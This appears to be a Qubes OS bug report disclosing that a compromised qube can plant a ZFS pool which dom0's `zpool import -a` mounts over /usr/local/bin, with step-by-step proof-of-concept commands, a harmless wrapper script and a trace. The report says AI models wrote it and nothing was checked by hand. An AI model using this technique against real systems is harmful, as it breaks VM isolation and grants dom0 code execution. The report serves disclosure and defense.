### Qubes OS release

Qubes OS 4.3.2, with zfs 2.4.4-1 and 2.4.5-1 in dom0.

### Brief summary

A compromised qube can write a ZFS pool to its own private volume. When the user runs `zpool import -a` in dom0, dom0 imports that pool and mounts its datasets where the pool says. A dataset mounted over `/usr/local/bin` then runs the qube's code as the dom0 user. This requires ZFS in dom0, which is opt-in. On Qubes OS 4.3.2 with zfs 2.4.4-1, the dom0 user's next `qvm-ls` ran a script from a halted qube on the default LVM pool.

### Steps to reproduce

1. Install ZFS in dom0 with `sudo qubes-dom0-update zfs zfs-dkms`, then run `sudo modprobe zfs`.
2. Create a qube: `qvm-create --label red --prop netvm='' test-vm`
3. To stand in for a pool that the qube builds itself, build a small pool in dom0 with a dataset that mounts at `/usr/local/bin`:
   ```
   truncate -s 128M /tmp/pool.img
   loop=$(sudo losetup -f --show /tmp/pool.img)
   sudo zpool create -o cachefile=none -R /mnt/build evil $loop
   sudo zfs create -o mountpoint=/usr/local/bin evil/bin
   printf '#!/bin/sh\necho "this qvm-ls comes from test-vm" >&2\nexec /usr/bin/qvm-ls "$@"\n' | sudo tee /mnt/build/usr/local/bin/qvm-ls >/dev/null
   sudo chmod 755 /mnt/build/usr/local/bin/qvm-ls
   sudo zpool export evil
   sudo losetup -d $loop
   ```
4. Write the image to the qube's private volume from inside the qube, delete the copy in dom0, and shut the qube down:
   ```
   qvm-run -p -u root test-vm 'cat > /dev/xvdb' < /tmp/pool.img
   rm /tmp/pool.img
   qvm-shutdown --wait test-vm
   ```
5. Run `sudo zpool import`, then `sudo zpool import -a`.
6. In a new dom0 terminal, run `findmnt /usr/local/bin` and `qvm-ls --raw-list | head -1`. A shell that ran `qvm-ls` before keeps using `/usr/bin/qvm-ls`, so it needs a new one.
7. Clean up with `sudo zpool export evil` and `qvm-remove -f test-vm`.

### Expected behavior

`zpool import` skips qube volumes, as LVM in dom0 does since [QSB-078](https://github.com/QubesOS/qubes-secpack/blob/main/QSBs/qsb-078-2022.txt).

### Actual behavior

dom0 lists and imports the pool from the qube's volume and mounts a dataset over `/usr/local/bin`, so `qvm-ls` in dom0 runs the script from that dataset.

### Additional information

Even the plain listing, `zpool import` without `-a`, makes the dom0 kernel load the qube's pool configuration.

On the tested system, a reboot imported only the dom0 pool from the cache file.

As a workaround, search only the persistent device links, for example with `sudo zpool import -d /dev/disk/by-id`. Qubes OS creates no such links for qube volumes. With the test qubes halted, this search listed the user's pools on a disk, a LUKS mapping and an LV, and none of the pools the qubes wrote. Pools on zvols have no such links, so this search doesn't find them.

Logs at PROOF_URL also cover zfs 2.4.5-1, qubes on a ZFS storage pool and running qubes.

<details><summary>Trace of steps 4 to 6 (Qubes OS 4.3.2, zfs 2.4.4-1)</summary>

The script used `set -x` to prefix commands with `+` and also ran `zpool status`.

```
+ qvm-run -p -u root test-vm 'cat > /dev/xvdb'
+ rm /tmp/pool.img
+ qvm-shutdown --wait test-vm
+ sudo zpool import
  pool: evil
    id: 7590912662264909213
 state: ONLINE
action: The pool can be imported using its name or numeric identifier.
config:

	evil                                ONLINE
	  qubes_dom0-vm--test--vm--private  ONLINE
+ sudo zpool import -a
+ sudo zpool status evil
+ grep -A1 -E '^\s+evil '
	evil                                ONLINE       0     0     0
	  qubes_dom0-vm--test--vm--private  ONLINE       0     0     0
+ findmnt /usr/local/bin
TARGET         SOURCE   FSTYPE OPTIONS
/usr/local/bin evil/bin zfs    rw,relatime,xattr,noacl,casesensitive
+ qvm-ls --raw-list
+ head -1
this qvm-ls comes from test-vm
anon-whonix
```

</details>

Written with AI assistance: AI models found and reproduced the problem and wrote this text, and nothing was checked by hand.
